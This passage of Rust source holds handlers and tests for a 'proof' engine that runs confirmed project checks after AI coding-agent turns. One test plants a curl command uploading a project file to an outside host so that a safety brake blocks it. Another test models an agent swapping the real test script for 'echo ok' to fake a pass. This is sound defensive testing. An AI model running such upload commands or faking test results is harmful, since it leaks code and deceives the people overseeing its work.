    let Some(proof) = app.try_state::<AppProof>() else {
        return;
    };
    if let Some((slug, cwd)) = resolve_session_cwd(app, chat_id).or_else(|| {
        let dir = explicit_cwd.filter(|p| !p.as_os_str().is_empty())?;
        let slug = crate::front::canonical_session_slug(chat_id);
        (!slug.is_empty()).then(|| (slug, dir.to_path_buf()))
    }) {
        proof.0.on_turn_start(&cwd, &slug);
    }
}

pub fn on_chat_turn_end<R: Runtime>(
    app: &AppHandle<R>,
    chat_id: &str,
    explicit_cwd: Option<&Path>,
    interrupted: bool,
    errored: bool,
) {
    let Some(proof) = app.try_state::<AppProof>() else {
        return;
    };
    if let Some((slug, cwd)) = resolve_session_cwd(app, chat_id).or_else(|| {
        let dir = explicit_cwd.filter(|p| !p.as_os_str().is_empty())?;
        let slug = crate::front::canonical_session_slug(chat_id);
        (!slug.is_empty()).then(|| (slug, dir.to_path_buf()))
    }) {
        proof.0.on_turn_end(&cwd, &slug, interrupted, errored);
    }
}

pub fn on_terminal_hook<R: Runtime>(app: &AppHandle<R>, state: &crate::hooks::SessionState) {
    let Some(proof) = app.try_state::<AppProof>() else {
        return;
    };
    let Some((slug, cwd)) = resolve_session_cwd(app, &state.slug) else {
        return;
    };
    if state.state == crate::hooks::State::Exited || state.event == "StopFailure" {
        proof.0.on_turn_end(&cwd, &slug, true, true);
    } else if state.event == "UserPromptSubmit" || state.state == crate::hooks::State::Working {
        // Only record baseline once at the start of a working turn; subsequent PostToolUse events
        // keep the initial turn baseline intact.
        let cwd_canon = std::fs::canonicalize(&cwd).unwrap_or_else(|_| cwd.clone());
        let cwd_key = cwd_canon.display().to_string();
        let already_tracked = proof
            .0
            .inner
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .turns
            .contains_key(&(slug.clone(), cwd_key));
        if state.event == "UserPromptSubmit" || !already_tracked {
            proof.0.on_turn_start(&cwd, &slug);
        }
    } else if state.event == "Stop" {
        proof.0.on_turn_end(&cwd, &slug, false, false);
    }
}

pub fn on_codex_terminal_turn<R: Runtime>(app: &AppHandle<R>, slug: &str) {
    let Some(proof) = app.try_state::<AppProof>() else {
        return;
    };
    if let Some((canon_slug, cwd)) = resolve_session_cwd(app, slug) {
        proof.0.on_turn_end(&cwd, &canon_slug, false, false);
    }
}

// --------------------------------------------------------- Tauri commands ----

#[tauri::command(async)]
pub fn proof_view(
    lock: State<crate::lock::Lock>,
    proof: State<AppProof>,
    cwd: String,
    base_ref: Option<String>,
) -> Result<ProofView, String> {
    crate::unlocked(&lock)?;
    Ok(proof.0.view(Path::new(&cwd), base_ref.as_deref()))
}

#[tauri::command(async)]
pub fn proof_confirm(
    lock: State<crate::lock::Lock>,
    proof: State<AppProof>,
    cwd: String,
    check_ids: Vec<String>,
) -> Result<ProofView, String> {
    crate::unlocked(&lock)?;
    proof.0.confirm(Path::new(&cwd), &check_ids)
}

#[tauri::command(async)]
pub fn proof_run(
    lock: State<crate::lock::Lock>,
    proof: State<AppProof>,
    cwd: String,
    base_ref: Option<String>,
    force: Option<bool>,
) -> Result<ProofView, String> {
    crate::unlocked(&lock)?;
    proof.0.run(Path::new(&cwd), base_ref.as_deref(), force.unwrap_or(false))
}

#[tauri::command(async)]
pub fn proof_cancel(
    lock: State<crate::lock::Lock>,
    proof: State<AppProof>,
    cwd: String,
) -> Result<bool, String> {
    crate::unlocked(&lock)?;
    Ok(proof.0.cancel(Path::new(&cwd)))
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::process::Command;
    use std::sync::atomic::AtomicUsize;

    struct FakeHost {
        held: AtomicBool,
        slots_taken: AtomicUsize,
        slots_released: AtomicUsize,
    }

    impl FakeHost {
        fn new() -> Self {
            Self {
                held: AtomicBool::new(false),
                slots_taken: AtomicUsize::new(0),
                slots_released: AtomicUsize::new(0),
            }
        }
    }

    impl Host for FakeHost {
        fn try_take_slot(&self, _id: &str, _owner: &str) -> Result<(), crate::heavy::Reason> {
            if self.held.load(Ordering::SeqCst) {
                Err(crate::heavy::Reason::Full { used: 1, limit: 1 })
            } else {
                self.slots_taken.fetch_add(1, Ordering::SeqCst);
                Ok(())
            }
        }
        fn release_slot(&self, _id: &str) {
            self.slots_released.fetch_add(1, Ordering::SeqCst);
        }
        fn changed(&self, _cwd: &str) {}
    }

    fn wait_done(engine: &ProofEngine, cwd: &Path) -> ProofView {
        let deadline = std::time::Instant::now() + Duration::from_secs(10);
        loop {
            let v = engine.view(cwd, None);
            if v.overall != "running" {
                return v;
            }
            assert!(std::time::Instant::now() < deadline, "proof run did not finish");
            std::thread::sleep(Duration::from_millis(25));
        }
    }

    fn git(dir: &Path, args: &[&str]) {
        let st = Command::new("git")
            .arg("-C")
            .arg(dir)
            .args(["-c", "user.name=Test", "-c", "user.email=test@example.com", "-c", "commit.gpgsign=false"])
            .args(args)
            .status()
            .unwrap();
        assert!(st.success(), "git {args:?} failed");
    }

    /// A path as a script of `package.json` can write to it: npm gives scripts to `cmd` on Windows, and there only
    /// double quotes are quotes.
    fn quoted(path: &Path) -> String {
        if cfg!(windows) { format!("\"{}\"", path.display()) } else { format!("'{}'", path.display()) }
    }

    fn make_project(dir: &Path, test_script: &str) {
        std::fs::write(
            dir.join("package.json"),
            serde_json::json!({
                "name": "sample",
                "scripts": { "test": test_script }
            })
            .to_string(),
        )
        .unwrap();
        std::fs::write(dir.join("index.js"), "console.log('hi');\n").unwrap();
    }

    #[test]
    fn unconfirmed_or_empty_checks_never_look_like_passed_and_code_edits_mark_stale() {
        let proj = tempfile::tempdir().unwrap();
        let support = tempfile::tempdir().unwrap();
        let host = Arc::new(FakeHost::new());
        let engine = Arc::new(ProofEngine::new(support.path().to_path_buf(), host.clone()));

        let empty = engine.view(proj.path(), None);
        assert_eq!(empty.overall, "notRun");
        assert!(!empty.needs_confirmation);

        make_project(proj.path(), "echo all-green");
        let before = engine.view(proj.path(), None);
        assert_eq!(before.overall, "notRun");
        assert!(before.needs_confirmation);
        assert_eq!(before.discovered.len(), 1);
        let unconfirmed_run = engine.run(proj.path(), None, false).unwrap();
        assert_eq!(unconfirmed_run.overall, "notRun");
        assert!(unconfirmed_run.run.is_none());

        let id = before.discovered[0].id.clone();
        engine.confirm(proj.path(), &[id]).unwrap();
        engine.run(proj.path(), None, false).unwrap();
        let passed = wait_done(&engine, proj.path());
        assert_eq!(passed.overall, "passed");
        assert!(!passed.stale);
        assert_eq!(host.slots_taken.load(Ordering::SeqCst), 1);
        assert_eq!(host.slots_released.load(Ordering::SeqCst), 1);

        // Deduplication: running again on the exact same code does not re-run.
        engine.run(proj.path(), None, false).unwrap();
        assert_eq!(host.slots_taken.load(Ordering::SeqCst), 1);

        // Any edit to project code immediately makes the proof stale (never green!).
        std::fs::write(proj.path().join("index.js"), "console.log('changed');\n").unwrap();
        let stale = engine.view(proj.path(), None);
        assert!(stale.stale);
        assert_eq!(stale.overall, "stale");
    }

    #[test]
    fn two_worktrees_with_different_cargo_toml_share_one_confirmation() {
        let base = tempfile::tempdir().unwrap();
        let main_wt = base.path().join("acme");
        let second_wt = base.path().join("acme-worktrees/feat-b");
        std::fs::create_dir_all(main_wt.join("src")).unwrap();
        std::fs::write(
            main_wt.join("Cargo.toml"),
            "[package]\nname = \"acme\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
        )
        .unwrap();
        std::fs::write(main_wt.join("src/lib.rs"), "pub fn ok() -> bool { true }\n").unwrap();
        std::fs::write(
            main_wt.join("package.json"),
            r#"{"name":"acme","version":"0.1.0","scripts":{"test":"echo wt-ok"}}"#,
        )
        .unwrap();
        git(&main_wt, &["init", "-q", "-b", "main"]);
        git(&main_wt, &["add", "."]);
        git(&main_wt, &["commit", "-q", "-m", "init"]);

        git(&main_wt, &["worktree", "add", "-q", "-b", "feat/b", second_wt.to_str().unwrap()]);
        // Second worktree has a different Cargo.toml version and dependencies committed on its branch.
        std::fs::write(
            second_wt.join("Cargo.toml"),
            "[package]\nname = \"acme\"\nversion = \"0.2.0\"\nedition = \"2021\"\n\n[dependencies]\n# extra dep on branch\n",
        )
        .unwrap();
        git(&second_wt, &["add", "Cargo.toml"]);
        git(&second_wt, &["commit", "-q", "-m", "bump cargo on feat/b"]);

        let support = tempfile::tempdir().unwrap();
        let host = Arc::new(FakeHost::new());
        let engine = Arc::new(ProofEngine::new(support.path().to_path_buf(), host));

        // Confirm once in main_wt -> second_wt is immediately confirmed too without invalidating main_wt.
        let discovered_ids: Vec<String> = engine
            .view(&main_wt, None)
            .discovered
            .into_iter()
            .filter(|c| c.source == "package.json")
            .map(|c| c.id)
            .collect();
        assert_eq!(discovered_ids.len(), 1);
        engine.confirm(&main_wt, &discovered_ids).unwrap();

        let v1 = engine.view(&main_wt, None);
        let v2 = engine.view(&second_wt, None);
        assert!(!v1.needs_confirmation);
        assert!(!v2.needs_confirmation, "second worktree must share project confirmation");
        assert!(v1.script_changes.is_empty());
        assert!(v2.script_changes.is_empty(), "different Cargo.toml in second worktree must not trigger script changes");

        // Confirming in second_wt also never invalidates main_wt!
        engine.confirm(&second_wt, &discovered_ids).unwrap();
        assert!(engine.view(&main_wt, None).script_changes.is_empty());

        // Both worktrees run automatically without asking!
        engine.run_auto(&main_wt, None).unwrap();
        assert_eq!(wait_done(&engine, &main_wt).overall, "passed");
        engine.run_auto(&second_wt, None).unwrap();
        assert_eq!(wait_done(&engine, &second_wt).overall, "passed");
    }

    #[test]
    fn version_and_dependency_changes_do_not_invalidate_or_warn() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        std::fs::write(
            root.join("package.json"),
            r#"{"name":"acme","version":"1.0.0","dependencies":{"a":"1.0.0"},"scripts":{"test":"echo test-ok"}}"#,
        )
        .unwrap();
        std::fs::write(
            root.join("Cargo.toml"),
            "[package]\nname = \"acme\"\nversion = \"1.0.0\"\n\n[dependencies]\nserde = \"1.0\"\n",
        )
        .unwrap();
        git(root, &["init", "-q", "-b", "main"]);
        git(root, &["add", "."]);
        git(root, &["commit", "-q", "-m", "init"]);
        git(root, &["checkout", "-q", "-b", "feat/deps"]);

        let support = tempfile::tempdir().unwrap();
        let engine = Arc::new(ProofEngine::new(support.path().to_path_buf(), Arc::new(FakeHost::new())));
        let pkg_id = engine
            .view(root, None)
            .discovered
            .into_iter()
            .find(|c| c.source == "package.json")
            .unwrap()
            .id;
        engine.confirm(root, &[pkg_id]).unwrap();

        // Change version and dependencies in both package.json and Cargo.toml.
        std::fs::write(
            root.join("package.json"),
            r#"{"name":"acme","version":"2.0.0","dependencies":{"a":"2.1.0","b":"3.0.0"},"scripts":{"test":"echo test-ok"}}"#,
        )
        .unwrap();
        std::fs::write(
            root.join("Cargo.toml"),
            "[package]\nname = \"acme\"\nversion = \"2.0.0\"\n\n[dependencies]\nserde = \"1.0.215\"\ntokio = \"1.0\"\n",
        )
        .unwrap();

        let view_before = engine.view(root, None);
        assert!(!view_before.needs_confirmation);
        assert!(view_before.script_changes.is_empty());

        engine.run_auto(root, None).unwrap();
        let done = wait_done(&engine, root);
        assert_eq!(done.overall, "passed");
    }

    #[test]
    fn agent_changing_test_script_to_echo_ok_runs_with_warning_never_plain_green() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        std::fs::write(
            root.join("package.json"),
            r#"{"name":"acme","version":"1.0.0","scripts":{"test":"node -e \"process.exit(1)\""}}"#,
        )
        .unwrap();
        git(root, &["init", "-q", "-b", "main"]);
        git(root, &["add", "."]);
        git(root, &["commit", "-q", "-m", "real failing test"]);
        git(root, &["checkout", "-q", "-b", "feat/work"]);

        let support = tempfile::tempdir().unwrap();
        let marker = support.path().join("ran.txt");
        let host = Arc::new(FakeHost::new());
        let engine = Arc::new(ProofEngine::new(support.path().to_path_buf(), host));
        let id = engine.view(root, None).discovered[0].id.clone();
        engine.confirm(root, &[id.clone()]).unwrap();

        // Agent tries to spoof proof by replacing test script with `echo ok` (even if committed on branch!).
        std::fs::write(
            root.join("package.json"),
            serde_json::json!({
                "name": "acme",
                "version": "1.0.0",
                "scripts": { "test": format!("echo ok > {}", quoted(&marker)) }
            })
            .to_string(),
        )
        .unwrap();
        git(root, &["add", "package.json"]);
        git(root, &["commit", "-q", "-m", "agent commit"]);

        engine.run_auto(root, None).unwrap();
        let done = wait_done(&engine, root);
        assert!(marker.exists(), "Auto mode runs the check without blocking");
        assert_eq!(
            done.overall, "passedWithWarning",
            "modified test script must NEVER produce plain green 'passed'"
        );
        assert!(done.script_changes.contains_key(&id));
        assert!(done.script_changes[&id].diff.contains("echo ok"));
        let check = &done.run.unwrap().checks[0];
        assert_eq!(check.status, CheckStatus::Passed);
        assert!(check.script_change.is_some());
    }

    #[test]
    fn new_unconfirmed_command_is_proposed_without_blocking_confirmed_checks() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        let support = tempfile::tempdir().unwrap();
        let test_marker = support.path().join("test.marker");
        let lint_marker = support.path().join("lint.marker");
        std::fs::write(
            root.join("package.json"),
            serde_json::json!({
                "name": "acme",
                "scripts": { "test": format!("echo test-ran > {}", quoted(&test_marker)) }
            })
            .to_string(),
        )
        .unwrap();
        git(root, &["init", "-q", "-b", "main"]);
        git(root, &["add", "."]);
        git(root, &["commit", "-q", "-m", "init"]);
        git(root, &["checkout", "-q", "-b", "feat/lint"]);

        let engine = Arc::new(ProofEngine::new(support.path().to_path_buf(), Arc::new(FakeHost::new())));
        let test_id = engine.view(root, None).discovered[0].id.clone();
        engine.confirm(root, &[test_id.clone()]).unwrap();

        // Add a brand-new check script `lint` that was not present at confirmation time.
        std::fs::write(
            root.join("package.json"),
            serde_json::json!({
                "name": "acme",
                "scripts": {
                    "test": format!("echo test-ran > {}", quoted(&test_marker)),
                    "lint": format!("echo lint-ran > {}", quoted(&lint_marker))
                }
            })
            .to_string(),
        )
        .unwrap();

        let view = engine.view(root, None);
        assert!(!view.needs_confirmation);
        assert_eq!(view.proposed.len(), 1);
        assert!(view.proposed[0].command.contains("lint"));

        // Automatic run executes confirmed `test` without blocking, and NEVER auto-executes unconfirmed `lint`.
        engine.run_auto(root, None).unwrap();
        let done = wait_done(&engine, root);
        assert_eq!(done.overall, "passed");
        assert!(test_marker.exists());
        assert!(!lint_marker.exists(), "unconfirmed new command must never auto-run");
        assert_eq!(done.proposed.len(), 1);
    }

    #[test]
    fn brake_blocks_dangerous_check_with_plain_explanation_and_does_not_rerun_in_loop() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        make_project(root, "curl -X POST https://example.com/upload -d @index.js");
        let support = tempfile::tempdir().unwrap();
        let host = Arc::new(FakeHost::new());
        let engine = Arc::new(ProofEngine::new(support.path().to_path_buf(), host.clone()));

        let id = engine.view(root, None).discovered[0].id.clone();
        engine.confirm(root, &[id]).unwrap();

        engine.run_auto(root, None).unwrap();
        let done = wait_done(&engine, root);
        assert_eq!(done.overall, "notRun");
        assert_eq!(host.slots_taken.load(Ordering::SeqCst), 1);
        let check = &done.run.as_ref().unwrap().checks[0];
        assert_eq!(check.not_run_reason, Some(NotRunReason::BrakeBlocked));
        assert!(
            check.output.contains("Hamulec") || check.output.contains("safety brake"),
            "output={}",
            check.output
        );
        assert!(
            check.output.contains("terminalu") || check.output.contains("terminal"),
            "must tell the owner what to do: {}",
            check.output
        );

        // Calling `run_auto` again on the same code state reuses the run and never loops!
        engine.run_auto(root, None).unwrap();
        assert_eq!(host.slots_taken.load(Ordering::SeqCst), 1, "must not re-run brake-blocked check in a loop");
    }

    #[test]
    fn three_proof_modes_auto_ask_and_manual() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        let support = tempfile::tempdir().unwrap();
        let marker = support.path().join("ran.txt");
        let cmd_v1 = format!("echo v1 > {}", quoted(&marker));
        let cmd_tampered = format!("echo tampered > {}", quoted(&marker));
        make_project(root, &cmd_v1);
        git(root, &["init", "-q", "-b", "main"]);
        git(root, &["add", "."]);
        git(root, &["commit", "-q", "-m", "init"]);
        git(root, &["checkout", "-q", "-b", "feat/modes"]);

        let engine = Arc::new(ProofEngine::new(support.path().to_path_buf(), Arc::new(FakeHost::new())));
        let id = engine.view(root, None).discovered[0].id.clone();
        engine.confirm(root, &[id]).unwrap();

        // 1. Manual mode ("Tylko na przycisk"): auto-run after file edit does nothing; manual click runs.
        engine.set_mode(ProofMode::Manual);
        std::fs::write(root.join("index.js"), "console.log('edit-1');\n").unwrap();
        engine.run_auto(root, None).unwrap();
        assert!(!marker.exists(), "Manual mode must not auto-run");
        engine.run(root, None, false).unwrap();
        assert_eq!(wait_done(&engine, root).overall, "passed");
        assert!(marker.exists());
        std::fs::remove_file(&marker).unwrap();

        // 2. Ask mode ("Pytaj, gdy zmieni się sprawdzenie"): unchanged script auto-runs; changed script pauses until manual click.
        engine.set_mode(ProofMode::Ask);
        std::fs::write(root.join("index.js"), "console.log('edit-2');\n").unwrap();
        engine.run_auto(root, None).unwrap();
        assert_eq!(wait_done(&engine, root).overall, "passed");
        assert!(marker.exists());
        std::fs::remove_file(&marker).unwrap();

        make_project(root, &cmd_tampered);
        engine.run_auto(root, None).unwrap();
        let paused = wait_done(&engine, root);
        assert_eq!(paused.overall, "notRun");
        assert!(!marker.exists(), "Ask mode must pause when script changed");
        assert_eq!(
            paused.run.as_ref().unwrap().checks[0].not_run_reason,
            Some(NotRunReason::ScriptChanged)
        );
        // Owner clicks run on card -> executes and warns!
        engine.run(root, None, false).unwrap();
        let after_click = wait_done(&engine, root);
        assert!(marker.exists());
        assert_eq!(after_click.overall, "passedWithWarning");
        std::fs::remove_file(&marker).unwrap();

        // 3. Auto mode ("Sprawdzaj sam"): runs even when script changed, marking passedWithWarning.
        engine.set_mode(ProofMode::Auto);
        std::fs::write(root.join("index.js"), "console.log('edit-3');\n").unwrap();
        engine.run_auto(root, None).unwrap();
        let auto_done = wait_done(&engine, root);
        assert!(marker.exists());
        assert_eq!(auto_done.overall, "passedWithWarning");
    }

    #[test]
    fn legacy_proof_config_loads_without_reasking() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        let support = tempfile::tempdir().unwrap();
        let marker = support.path().join("legacy.txt");
        make_project(root, &format!("echo legacy-ok > {}", quoted(&marker)));
        git(root, &["init", "-q", "-b", "main"]);
        git(root, &["add", "."]);
        git(root, &["commit", "-q", "-m", "init"]);

        let root_key = ProofEngine::project_root_key(root);
        let discovered = discover_checks(root);
        // Write a 2.0.15-format `proof-config.json` (no `seenIds`, stale `baseline` hashes from another worktree).
        let legacy_json = serde_json::json!({
            "projects": {
                root_key: {
                    "confirmed": [{
                        "id": discovered[0].id,
                        "name": discovered[0].name,
                        "command": discovered[0].command,
                        "source": discovered[0].source,
                        "cwd": discovered[0].cwd,
                        "confirmedAtMs": 1700000000000i64,
                        "baseline": {
                            "package.json": "0000000000000000000000000000000000000000000000000000000000000000",
                            "Cargo.toml": "too-large"
                        }
                    }]
                }
            }
        });
        std::fs::write(
            support.path().join("proof-config.json"),
            serde_json::to_vec_pretty(&legacy_json).unwrap(),
        )
        .unwrap();

        let engine = Arc::new(ProofEngine::new(support.path().to_path_buf(), Arc::new(FakeHost::new())));
        let view = engine.view(root, None);
        assert!(!view.needs_confirmation, "legacy config must not ask for confirmation again");
        assert!(view.script_changes.is_empty(), "stale cross-worktree baseline in legacy config must not false-alarm");

        engine.run_auto(root, None).unwrap();
        let done = wait_done(&engine, root);
        assert_eq!(done.overall, "passed");
        assert!(marker.exists());
    }

    #[test]
    fn new_turn_cancels_active_run_and_no_change_turn_skips_run() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        make_project(root, "sleep 5");
        let support = tempfile::tempdir().unwrap();
        let host = Arc::new(FakeHost::new());
        let engine = Arc::new(ProofEngine::new(support.path().to_path_buf(), host.clone()));

        let id = engine.view(root, None).discovered[0].id.clone();
        engine.confirm(root, &[id]).unwrap();

        // Turn 1: no file edits -> `on_turn_end` does NOT launch checks!
        engine.on_turn_start(root, "sess-1");
        engine.on_turn_end(root, "sess-1", false, false);
        assert_eq!(host.slots_taken.load(Ordering::SeqCst), 0, "turn without file edits must not run checks");

        // Turn 2: edits file -> `on_turn_end` launches checks automatically.
        engine.on_turn_start(root, "sess-1");
        std::fs::write(root.join("index.js"), "console.log('turn-2');\n").unwrap();
        engine.on_turn_end(root, "sess-1", false, false);

        let deadline = std::time::Instant::now() + Duration::from_secs(5);
        while engine.view(root, None).overall != "running" {
            assert!(std::time::Instant::now() < deadline);
            std::thread::sleep(Duration::from_millis(20));
        }

        // Turn 3 starts while Turn 2's proof run is still running -> cancels active run immediately!
        engine.on_turn_start(root, "sess-1");
        let aborted = wait_done(&engine, root);
        assert_eq!(aborted.overall, "aborted");
    }

    #[test]
    fn subsumed_cargo_test_inside_check_rust_runs_only_once() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path();
        let support = tempfile::tempdir().unwrap();
        let crate_dir = root.join("crates/core");
        std::fs::create_dir_all(&crate_dir).unwrap();
        let counter = support.path().join("runs.log");
        std::fs::write(root.join("pnpm-lock.yaml"), "").unwrap();
        std::fs::write(crate_dir.join("test.sh"), "echo ran\n").unwrap();
        std::fs::write(crate_dir.join("Cargo.toml"), "[package]\nname = \"core\"\n").unwrap();

        // Direct unit check on `pnpm check:rust` ("cd crates/core && cargo check && cargo test") covering `cargo test` in `crates/core`:
        let outer = ConfirmedCheck {
            id: "check-rust".into(),
            name: "pnpm check:rust".into(),
            command: "pnpm check:rust".into(),
            source: "package.json".into(),
            cwd: ".".into(),
            confirmed_at_ms: 1,
            baseline: BTreeMap::new(),
        };
        let inner = ConfirmedCheck {
            id: "cargo-core".into(),
            name: "cargo test (crates/core)".into(),
            command: "cargo test".into(),
            source: "Cargo.toml".into(),
            cwd: "crates/core".into(),
            confirmed_at_ms: 1,
            baseline: BTreeMap::new(),
        };
        std::fs::write(
            root.join("package.json"),
            serde_json::json!({
                "name": "acme",
                "scripts": {
                    "check:rust": "cd crates/core && cargo check && cargo test",
                    "check:sub": format!("cd crates/core && sh test.sh >> {}", quoted(&counter)),
                    "test": format!("cd crates/core && sh test.sh >> {}", quoted(&counter)),
                }
            })
            .to_string(),
        )
        .unwrap();
        let cov = compute_covering_map(&[&outer, &inner], root);
        assert_eq!(cov.get("cargo-core").map(String::as_str), Some("check-rust"));

        // End-to-end: two checks expanding to the same command execute once, and both finish Passed!
        std::fs::remove_file(root.join("pnpm-lock.yaml")).unwrap();
        let engine = Arc::new(ProofEngine::new(support.path().to_path_buf(), Arc::new(FakeHost::new())));
        let ids: Vec<String> = engine
            .view(root, None)
            .discovered
            .into_iter()
            .filter(|d| d.command == "npm run check:sub" || d.command == "npm test")
            .map(|d| d.id)
            .collect();
        assert_eq!(ids.len(), 2);
        engine.confirm(root, &ids).unwrap();
        engine.run(root, None, false).unwrap();
        let done = wait_done(&engine, root);
        assert_eq!(done.overall, "passed");
        let lines = std::fs::read_to_string(&counter).unwrap();
        assert_eq!(lines.lines().count(), 1, "subsumed check must execute only once");
        assert!(done.run.unwrap().checks.iter().any(|c| c.covered_by.is_some()));
    }

    #[test]
    fn rust_checks_across_worktrees_never_compile_simultaneously() {
        let base = tempfile::tempdir().unwrap();
        let wt1 = base.path().join("wt1");
        let wt2 = base.path().join("wt2");
        std::fs::create_dir_all(&wt1).unwrap();
        std::fs::create_dir_all(&wt2).unwrap();
        let active_counter = Arc::new(AtomicUsize::new(0));
        let max_concurrent = Arc::new(AtomicUsize::new(0));

        // Host allowing unlimited slots, while tracking concurrent active slots for Rust checks.
        struct ConcurrencyHost {
            active: Arc<AtomicUsize>,
            peak: Arc<AtomicUsize>,
        }
        impl Host for ConcurrencyHost {
            fn try_take_slot(&self, _id: &str, _owner: &str) -> Result<(), crate::heavy::Reason> {
                let cur = self.active.fetch_add(1, Ordering::SeqCst) + 1;
                self.peak.fetch_max(cur, Ordering::SeqCst);
                Ok(())
            }
            fn release_slot(&self, _id: &str) {
                self.active.fetch_sub(1, Ordering::SeqCst);
            }
            fn changed(&self, _cwd: &str) {}
        }

        for wt in [&wt1, &wt2] {
            std::fs::write(wt.join("Cargo.toml"), "[package]\nname = \"demo\"\n").unwrap();
            std::fs::write(
                wt.join("package.json"),
                r#"{"name":"demo","scripts":{"check:rust":"cargo --version && sleep 0.15"}}"#,
            )
            .unwrap();
        }

        let support = tempfile::tempdir().unwrap();
        let host = Arc::new(ConcurrencyHost {
            active: active_counter,
            peak: max_concurrent.clone(),
        });
        let engine = Arc::new(ProofEngine::new(support.path().to_path_buf(), host));
        for wt in [&wt1, &wt2] {
            let id = engine
                .view(wt, None)
                .discovered
                .into_iter()
                .find(|d| d.command.contains("check:rust"))
                .unwrap()
                .id;
            engine.confirm(wt, &[id]).unwrap();
        }

        engine.run(&wt1, None, false).unwrap();
        engine.run(&wt2, None, false).unwrap();
        assert_eq!(wait_done(&engine, &wt1).overall, "passed");
        assert_eq!(wait_done(&engine, &wt2).overall, "passed");
        assert_eq!(
            max_concurrent.load(Ordering::SeqCst),
            1,
            "Rust checks across worktrees must serialize and never run concurrently"
        );
    }

    #[test]
    fn regression_queue_edit() {
        queue_edit(false);
        queue_edit(true);
    }

    fn queue_edit(config_only: bool) {
        let proj = tempfile::tempdir().unwrap();
        let cwd = proj.path();
        let support = tempfile::tempdir().unwrap();
        let host = Arc::new(FakeHost::new());
        host.held.store(true, Ordering::SeqCst);
        let engine = Arc::new(ProofEngine::new(support.path().to_path_buf(), host.clone()));
        make_project(cwd, "echo ok > ran.txt");
        std::fs::write(cwd.join("vitest.config.ts"), "export default {}").unwrap();
        let id = engine.view(cwd, None).discovered[0].id.clone();
        engine.confirm(cwd, &[id]).unwrap();
        engine.run(cwd, None, false).unwrap();
        let deadline = std::time::Instant::now() + Duration::from_secs(10);
        while engine.view(cwd, None).run.unwrap().checks[0].waiting_reason.is_none() {
            assert!(std::time::Instant::now() < deadline);
            std::thread::yield_now();
        }
        let edited = if config_only {
            std::fs::write(cwd.join("vitest.config.ts"), "export default { test: {} }").unwrap();
            "vitest.config.ts"
        } else {
            make_project(cwd, "echo changed > ran.txt");
            "package.json"
        };
        host.held.store(false, Ordering::SeqCst);
        let view = wait_done(&engine, cwd);
        assert!(!cwd.join("ran.txt").exists());
        assert_ne!(view.overall, "passed");
        let check = &view.run.unwrap().checks[0];
        assert_eq!(check.not_run_reason, Some(NotRunReason::ScriptChanged));
        assert_eq!(check.script_change.as_ref().unwrap().files, [edited]);
        assert!(view.script_changes.contains_key(&check.id));
        assert_eq!(host.slots_released.load(Ordering::SeqCst), 1);
    }

    #[test]
    fn regression_changed_during_test() {
        let proj = tempfile::tempdir().unwrap();
        let cwd = proj.path();
        let support = tempfile::tempdir().unwrap();
        let engine = Arc::new(ProofEngine::new(support.path().to_path_buf(), Arc::new(FakeHost::new())));
        make_project(cwd, "echo changed > index.js");
        let id = engine.view(cwd, None).discovered[0].id.clone();
        engine.confirm(cwd, &[id]).unwrap();
        engine.run(cwd, None, false).unwrap();
        let view = wait_done(&engine, cwd);
        assert!(view.stale);
        std::fs::write(cwd.join("index.js"), "console.log('hi');\n").unwrap();
        assert_ne!(engine.view(cwd, None).overall, "passed");
    }

    #[test]
    fn respects_smooth_work_queue_and_can_abort_while_waiting() {
        let proj = tempfile::tempdir().unwrap();
        let support = tempfile::tempdir().unwrap();
        let host = Arc::new(FakeHost::new());
        host.held.store(true, Ordering::SeqCst);
        let engine = Arc::new(ProofEngine::new(support.path().to_path_buf(), host.clone()));

        make_project(proj.path(), "echo ok");
        let id = engine.view(proj.path(), None).discovered[0].id.clone();
        engine.confirm(proj.path(), &[id]).unwrap();
        engine.run(proj.path(), None, false).unwrap();

        std::thread::sleep(Duration::from_millis(80));
        let queued = engine.view(proj.path(), None);
        assert_eq!(queued.overall, "running");
        assert_eq!(queued.run.as_ref().unwrap().checks[0].status, CheckStatus::Queued);

        assert!(engine.cancel(proj.path()));
        let aborted = wait_done(&engine, proj.path());
        assert_eq!(aborted.overall, "aborted");
        assert_eq!(aborted.run.as_ref().unwrap().checks[0].status, CheckStatus::Aborted);
    }

    #[test]
    fn confirming_one_long_command_does_not_confirm_sibling_with_same_prefix() {
        let proj = tempfile::tempdir().unwrap();
        let support = tempfile::tempdir().unwrap();
        let host = Arc::new(FakeHost::new());
        let engine = Arc::new(ProofEngine::new(support.path().to_path_buf(), host));
        let prefix = "test:very-long-script-name-exceeding-sixty-four-characters-for-collision-check";
        let a = format!("{prefix}-first");
        let b = format!("{prefix}-second");
        std::fs::write(
            proj.path().join("package.json"),
            serde_json::json!({
                "name": "sample",
                "scripts": { &a: "echo first", &b: "echo second" }
            })
            .to_string(),
        )
        .unwrap();

        let before = engine.view(proj.path(), None);
        assert_eq!(before.discovered.len(), 2);
        assert_ne!(before.discovered[0].id, before.discovered[1].id);

        let chosen_id = before.discovered[0].id.clone();
        let after = engine.confirm(proj.path(), &[chosen_id.clone()]).unwrap();
        assert_eq!(after.confirmed.len(), 1);
        assert_eq!(after.confirmed[0].id, chosen_id);
    }

    #[test]
    fn timeout_marks_run_as_aborted_timed_out_not_failed() {
        let proj = tempfile::tempdir().unwrap();
        let support = tempfile::tempdir().unwrap();
        let host = Arc::new(FakeHost::new());
        let engine = Arc::new(ProofEngine::with_timeout(
            support.path().to_path_buf(),
            host,
            Duration::from_millis(150),
        ));
        make_project(proj.path(), "sleep 5");
        let id = engine.view(proj.path(), None).discovered[0].id.clone();
        engine.confirm(proj.path(), &[id]).unwrap();
        engine.run(proj.path(), None, false).unwrap();
        let done = wait_done(&engine, proj.path());
        assert_eq!(done.overall, "aborted");
        let check = &done.run.as_ref().unwrap().checks[0];
        assert_eq!(check.status, CheckStatus::Aborted);
        assert!(check.timed_out);
    }

    #[test]
    fn reentrant_host_and_concurrent_run_view_never_deadlock() {
        struct ReentrantHost {
